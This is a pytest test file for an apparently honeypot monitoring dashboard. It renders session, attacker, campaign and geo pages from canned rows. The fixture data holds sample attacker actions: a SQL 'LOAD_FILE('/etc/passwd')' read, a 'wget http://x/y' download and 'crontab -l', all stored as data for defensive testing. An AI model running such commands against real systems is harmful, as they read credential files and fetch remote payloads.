"""Render every dashboard page against canned rows (no database needed)."""

import re
from datetime import datetime, timedelta, timezone

import pytest
from fastapi.testclient import TestClient

from api import main

NOW = datetime.now(timezone.utc)
SESSION = {
    "id": "6907f590-c3cb-535d-ada3-dc3df9cfb1d2", "src_ip": "203.0.113.7", "username": "root",
    "protocol": "mysql", "commands_count": 3,
    "malicious_count": 1, "login_attempts": 1, "login_success": True, "start_time": NOW,
    "end_time": NOW, "duration_seconds": 75,
}
ATTACKER = {"src_ip": "203.0.113.7", "username": "root",
            "protocols": ["mysql", "ssh"], "total_connections": 4, "total_commands": 9,
            "first_seen": NOW, "last_seen": NOW, "malicious": 1,
            "threat_level": "critical", "labels": ["lateral_movement", "used_breadcrumb"],
            "kill_chain": ["Initial Access", "Lateral Movement"], "campaign_id": "CMP-1"}
CAMPAIGN = {"id": "CMP-1", "first_seen": NOW, "last_seen": NOW, "ip_count": 2, "session_count": 3,
            "protocols": ["ssh", "mysql"], "indicators": [{"type": "breadcrumb", "value": "app-db-env"}]}
ACTIONS = [
    {"action_seq": 1, "action_type": "connection", "command": "", "is_malicious": False, "details": {},
     "timestamp": NOW, "rl_action": "", "rl_pattern": "", "username": "", "password": ""},
    {"action_seq": 2, "action_type": "authentication", "command": "MySQL login root", "is_malicious": False,
     "details": {"auth_hash": "$mysqlna$aa*bb", "client_attributes": {"_client_name": "pymysql"}},
     "timestamp": NOW, "rl_action": "", "rl_pattern": "", "username": "root", "password": ""},
    {"action_seq": 3, "action_type": "query", "command": "SELECT LOAD_FILE('/etc/passwd')", "is_malicious": True,
     "details": {}, "timestamp": NOW, "rl_action": "", "rl_pattern": "file_read", "username": "root", "password": ""},
    {"action_seq": 4, "action_type": "command", "command": "wget http://x/y", "is_malicious": True, "details": {},
     "timestamp": NOW, "rl_action": "FAKE", "rl_pattern": "download", "username": "root", "password": ""},
    {"action_seq": 5, "action_type": "mail_captured", "command": "MAIL FROM", "is_malicious": True,
     "details": {"mail_from": "a@b.example", "rcpt_count": 2, "subject": "Hi", "urls": ["http://x"], "size": 10},
     "timestamp": NOW, "rl_action": "", "rl_pattern": "", "username": "", "password": ""},
    {"action_seq": 6, "action_type": "disconnection", "command": "", "is_malicious": False,
     "details": {"duration": 75, "reason": "client closed"}, "timestamp": NOW,
     "rl_action": "", "rl_pattern": "", "username": "", "password": ""},
]
GENERIC = {**SESSION, **ATTACKER, "session_id": SESSION["id"], "severity": "critical", "kind": "lateral_movement",
           "title": "Lateral movement: deploy → jenkins-01", "hits": 2, "threat_level": "critical",
           "labels": ["lateral_movement"], "kill_chain": ["Initial Access", "Lateral Movement"], "campaign_id": "CMP-1",
           "tactic": "Lateral Movement", "technique": "T1021.004", "ips": 1, "mitre_technique": "T1021.004",
           "mitre_tactic": "Lateral Movement", "host": "jenkins-01", "breadcrumb": "db-deploy", "to_host": "jenkins-01",
           "success": True, "from_host": "web-prod-01", "reason": None, "uses": 1, "used_on": ["ssh"],
           "last_used": NOW, "ip_count": 2, "session_count": 3, "indicators": [{"type": "url", "value": "http://x"}],
           "first_seen": NOW, "policy": "learning", "avg_commands": 4, "avg_duration": 30, "avg_intel": 6, "pct_long": 40, "action_type": "query", "command": "SELECT 1",
           "rl_action": "ALLOW", "rl_pattern": "none", "is_malicious": True, "created_at": NOW, "c": 3,
           "sessions": 3, "hostile": 1, "timestamp": NOW,
           "value": "root", "password": "admin", "attempts": 2, "sources": 1, "accepted": True,
           "details": {"filename": "bot.sh", "size": 12, "mail_from": "a@b", "rcpt_to": ["x@y"], "subject": "s"}}


async def fake_rows(query, *args):
    if "FROM campaigns" in query:
        return [CAMPAIGN]
    if "generate_series" in query:
        assert isinstance(args[0], timedelta), "asyncpg needs a timedelta for an interval"
        n = args[1]  # bucket count
        return [{"t": NOW - timedelta(hours=n - 1 - i), "sessions": i % 4, "hostile": i % 2} for i in range(n)]
    if "FROM session_actions WHERE session_id" in query:
        return ACTIONS
    if "GROUP BY protocol" in query or "GROUP BY s.protocol" in query and "rl_action" not in query:
        return [{"protocol": "ssh", "c": 5, "sessions": 5, "attackers": 2, "commands": 9, "logins": 4,
                 "malicious": 2, "hostile": 1, "last_seen": NOW}]
    if "s.protocol, a.rl_action" in query:
        return [{"protocol": "ssh", "rl_action": "FAKE", "c": 3}, {"protocol": "ssh", "rl_action": "BLOCK", "c": 1}]
    return [GENERIC]


async def fake_row(query, *args):
    if "FROM sessions WHERE id" in query:
        return SESSION if args[0] == SESSION["id"] else None
    if "FROM attackers WHERE src_ip" in query:
        return ATTACKER if args[0] == ATTACKER["src_ip"] else None
    if "FROM campaigns WHERE id" in query:
        return CAMPAIGN
    if "credential_pairs" in query:
        return {"malicious": 1, "credential_pairs": 2, "session_count": 4, "action_count": 6}
    return {"attackers": 3, "attackers_24h": 1, "sessions": 5, "sessions_24h": 2, "commands": 9,
            "commands_24h": 4, "malicious": 2, "hostile_sessions": 1}


async def fake_q_table():
    return [{"state": "download|early|bot", "pattern": "download", "phase": "early", "profile": "bot",
             "scores": {"FAKE": 4.2, "ALLOW": 3.1}, "tries": 7, "best": "FAKE"}]


@pytest.fixture
def client(monkeypatch):
    monkeypatch.setattr(main, "fetch_rows", fake_rows)
    monkeypatch.setattr(main, "fetch_row", fake_row)
    monkeypatch.setattr(main, "shared_q_table", fake_q_table)
    return TestClient(main.app)


@pytest.mark.parametrize("path", [
    "/", "/sessions", "/sessions?protocol=ssh", "/sessions?protocol=bogus", f"/sessions/{SESSION['id']}",
    "/attackers", "/attackers/203.0.113.7", "/credentials", "/credentials?protocol=mysql", "/captures", "/rl",
    "/alerts", "/alerts?severity=critical", "/campaigns", "/attack", "/infrastructure",
])
def test_pages_render(client, path):
    r = client.get(path)
    assert r.status_code == 200, r.text[:500]
    assert "CRUXTRAP" in r.text and "Traceback" not in r.text


def test_session_timeline_content(client):
    html = client.get(f"/sessions/{SESSION['id']}").text
    assert "$mysqlna$aa*bb" in html and "file read" in html and "rl-FAKE" in html
    assert "Email captured" in html and "1m 15s" in html


def test_not_found_pages(client):
    for path in ("/sessions/nope", "/attackers/198.51.100.1", "/does-not-exist"):
        r = client.get(path)
        assert r.status_code == 404 and "Back to overview" in r.text
    assert client.get("/api/nope").json() == {"detail": "Not Found"}


def test_filters():
    assert main._duration(5) == "5s" and main._duration(75) == "1m 15s" and main._duration(3725) == "1h 02m"
    assert main._num(1234567) == "1,234,567" and main._num(None) == "0"


def test_live_feed_endpoint(client):
    items = client.get("/api/feed?after=2026-01-01T00:00:00").json()
    assert items and {"session_id", "command", "protocol", "src_ip", "created_at"} <= set(items[0])
    assert client.get("/api/feed?after=not-a-date").status_code == 200


def test_short_session_id_redirects(client):
    r = client.get("/sessions/6907f590", follow_redirects=False)
    assert r.status_code == 307 and r.headers["location"] == f"/sessions/{SESSION['id']}"


def test_page_shell_has_palette_and_motion_hooks(client):
    html = client.get("/").text
    assert 'class="palette"' in html and "data-palette-open" in html and "data-live-feed" in html


def test_correlation_views_show_their_data(client):
    assert "T1021.004" in client.get("/attack").text
    profile = client.get("/attackers/203.0.113.7").text
    assert "killchain" in profile and "threat-critical" in profile and "CMP-1" in profile
    infra_page = client.get("/infrastructure").text
    assert "ts-01" in infra_page and "corp.northbridge.local" in infra_page and "app_rw" in infra_page
    rl = client.get("/rl").text
    assert "Learning vs static" in rl and "download" in rl


def test_nul_bytes_never_reach_the_database(client, monkeypatch):
    # PostgreSQL rejects NUL in text; such URLs must get a clean 400, not a 500.
    def strict(fake):
        async def call(sql, *args):
            assert not any("\x00" in str(a) for a in args), "NUL sent to PostgreSQL"
            return await fake(sql, *args)
        return call
    monkeypatch.setattr(main, "fetch_row", strict(fake_row))
    monkeypatch.setattr(main, "fetch_rows", strict(fake_rows))
    for path in ("/sessions/%00", "/attackers/%00", "/attackers/1.2.3.4%00", "/sessions?protocol=%00",
                 "/alerts?severity=%00", "/api/feed?after=%00", "/credentials?protocol=a%00b"):
        r = client.get(path)
        assert r.status_code == 400, (path, r.status_code)
        assert "Traceback" not in r.text


def test_activity_api_ranges(client):
    assert len(client.get("/api/activity?range=7d").json()["buckets"]) == 7
    assert len(client.get("/api/activity?range=1h").json()["buckets"]) == 12
    bad = client.get("/api/activity?range=bogus").json()
    assert bad["range"] == "24h" and len(bad["buckets"]) == 24
    assert set(bad["buckets"][0]) == {"t", "sessions", "hostile"} and bad["max"] >= 1


def test_map_api_lists_company_hosts(client):
    data = client.get("/api/map").json()
    names = {h["name"] for h in data["hosts"]}
    assert {"web-prod-01", "db-prod-01", "ts-01", "jenkins-01"} <= names and len(names) == 10
    assert any(link["from"] == "internet" for link in data["links"])
    assert all({"protocol", "host", "src_ip", "hostile", "at"} <= set(r) for r in data["recent"])


def test_overview_has_map_and_range_chart(client):
    html = client.get("/").text
    assert "data-netmap" in html
    for host in ("web-prod-01", "db-prod-01", "ts-01", "jenkins-01", "iot-gw-01", "dc-01"):
        assert html.count(f'data-node="{host}"') == 1, host
    assert 'data-node="internet"' in html
    assert 'data-range="1h"' in html and 'data-range="7d"' in html
    assert 'class="donut"' in html


def test_attacker_story_and_tabs(client):
    html = client.get("/attackers/203.0.113.7").text
    assert 'class="story"' in html and "Lateral Movement" in html
    assert 'role="tablist"' in html
    for tab in ("timeline", "credentials", "sessions", "alerts"):
        assert f'id="tab-{tab}"' in html, tab
    assert "<details" in html  # timeline grouped by session
    assert "Hostile actions</h2>" not in html


def test_only_one_nav_item_is_active(client):
    # '/attackers' starts with '/attack': the ATT&CK matrix item must not light up too.
    for path in ("/attackers/203.0.113.7", "/attackers", "/attack", "/sessions/" + SESSION["id"], "/"):
        assert client.get(path).text.count('aria-current="page"') == 1, path


def test_keyboard_shortcuts_help_is_on_every_page(client):
    for path in ("/", "/alerts", "/attackers/203.0.113.7"):
        html = client.get(path).text
        assert "data-shortcuts-dialog" in html and "g then o" in html and "data-shortcuts-open" in html


def test_attacker_page_keeps_late_activity_when_actions_are_many(client, monkeypatch):
    # A brute-forcer: hundreds of failed logins first, the real attack much later.
    fails = [{**GENERIC, "action_type": "login_failure", "mitre_tactic": "Credential Access",
              "mitre_technique": "T1110.001", "command": "", "is_malicious": False,
              "session_id": f"s{i}", "timestamp": NOW - timedelta(hours=5) + timedelta(seconds=i)} for i in range(300)]
    firsts = [{**GENERIC, "action_type": "login_failure", "mitre_tactic": "Credential Access", "command": "",
               "session_id": "s0", "timestamp": NOW - timedelta(hours=5)},
              {**GENERIC, "action_type": "command", "mitre_tactic": "Persistence", "command": "crontab -l",
               "session_id": "late", "timestamp": NOW}]

    async def rows(query, *args):
        if "DISTINCT ON (a.mitre_tactic)" in query:
            return firsts
        if "ORDER BY a.timestamp DESC" in query and "LIMIT 300" in query:
            return list(reversed(fails))
        return await fake_rows(query, *args)

    async def row(query, *args):
        if "credential_pairs" in query:
            return {"malicious": 1, "credential_pairs": 2, "session_count": 4, "action_count": 1000}
        return await fake_row(query, *args)

    monkeypatch.setattr(main, "fetch_rows", rows)
    monkeypatch.setattr(main, "fetch_row", row)
    html = client.get("/attackers/203.0.113.7").text
    assert "Set up persistence" in html  # the story sees every action, not just the first 300
    assert "newest 300 of 1,000 actions" in html.replace("Showing the ", "")


def test_clock_times_are_left_to_the_browser(client):
    # One timezone everywhere: the page marks times and app.js shows them in local time,
    # so the chart axis reads the same before and after switching ranges.
    import re
    overview = client.get("/").text
    axis = overview[overview.index("data-axis"):]
    axis = axis[:axis.index("</div>")]
    assert len(re.findall(r'<time datetime="[^"]+" data-clock="hm">', axis)) == 4
    attacker = client.get("/attackers/203.0.113.7").text
    story = attacker[attacker.index('class="story"'):attacker.index('</ol>', attacker.index('class="story"'))]
    assert 'data-clock="hms"' in story


def test_location_appears_only_on_the_origins_tab(client, monkeypatch):
    # GeoIP lives on its own tab (/geo); every other page stays location-free.
    def strict(fake):
        async def call(sql, *args):
            assert not re.search(r"\b(country|city)\b", sql), sql[:120]
            return await fake(sql, *args)
        return call
    monkeypatch.setattr(main, "fetch_row", strict(fake_row))
    monkeypatch.setattr(main, "fetch_rows", strict(fake_rows))
    for path in ("/", "/sessions", f"/sessions/{SESSION['id']}", "/attackers", "/attackers/203.0.113.7",
                 "/campaigns", "/captures", "/api/stats"):
        r = client.get(path)
        assert r.status_code == 200, path
        assert "Top origins" not in r.text and ">Origin<" not in r.text and "country" not in r.text.lower(), path


GEO_POINT = {"src_ip": "203.0.113.7", "country": "Germany", "country_code": "DE", "city": "Berlin",
             "latitude": 52.52, "longitude": 13.40, "scope": "public", "threat_level": "critical",
             "total_connections": 4, "protocols": ["ssh"], "last_seen": NOW}


def test_origins_tab(client, monkeypatch):
    async def rows(query, *args):
        if "attacker_geo" in query and "GROUP BY g.country" in query:
            return [{"country": "Germany", "country_code": "DE", "attackers": 2, "connections": 9}]
        if "attacker_geo" in query and "GROUP BY g.scope" in query:
            return [{"scope": "public", "c": 2}, {"scope": "private", "c": 3}]
        if "attacker_geo" in query:
            return [GEO_POINT, {**GEO_POINT, "src_ip": "192.0.2.2", "scope": "private", "country": None,
                                "country_code": None, "city": None, "latitude": None, "longitude": None}]
        return await fake_rows(query, *args)
    monkeypatch.setattr(main, "fetch_rows", rows)
    html = client.get("/geo").text
    assert "Origins" in html and 'aria-current="page"' in html[html.index('href="/geo"') - 40:html.index('href="/geo"') + 80]
    assert "data-worldmap" in html and html.count('class="geo-dot') == 1    # only located attackers get a dot
    assert "\U0001F1E9\U0001F1EA" in html and "Germany" in html and "Berlin" in html   # flag + names
    assert "Private network" in html                                       # the unlocated one is explained


def test_origins_tab_with_no_data(client, monkeypatch):
    async def rows(query, *args):
        return [] if "attacker_geo" in query else await fake_rows(query, *args)
    monkeypatch.setattr(main, "fetch_rows", rows)
    r = client.get("/geo")
    assert r.status_code == 200 and "No located attackers yet" in r.text
